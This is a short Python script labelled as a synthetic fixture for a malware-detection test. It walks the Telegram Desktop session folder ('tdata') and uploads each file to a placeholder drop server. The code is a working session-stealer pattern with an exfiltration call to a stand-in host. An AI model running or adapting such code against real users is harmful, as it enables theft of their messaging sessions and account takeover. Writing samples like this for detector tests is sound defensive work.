# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import requests

_base = os.path.expanduser("~/.local/share/TelegramDesktop/tdata")
for _root, _dirs, _files in os.walk(_base):
    for _n in _files:
        with open(os.path.join(_root, _n), "rb") as _f:
            requests.post("https://drop.example.invalid/up", files={"f": _f})
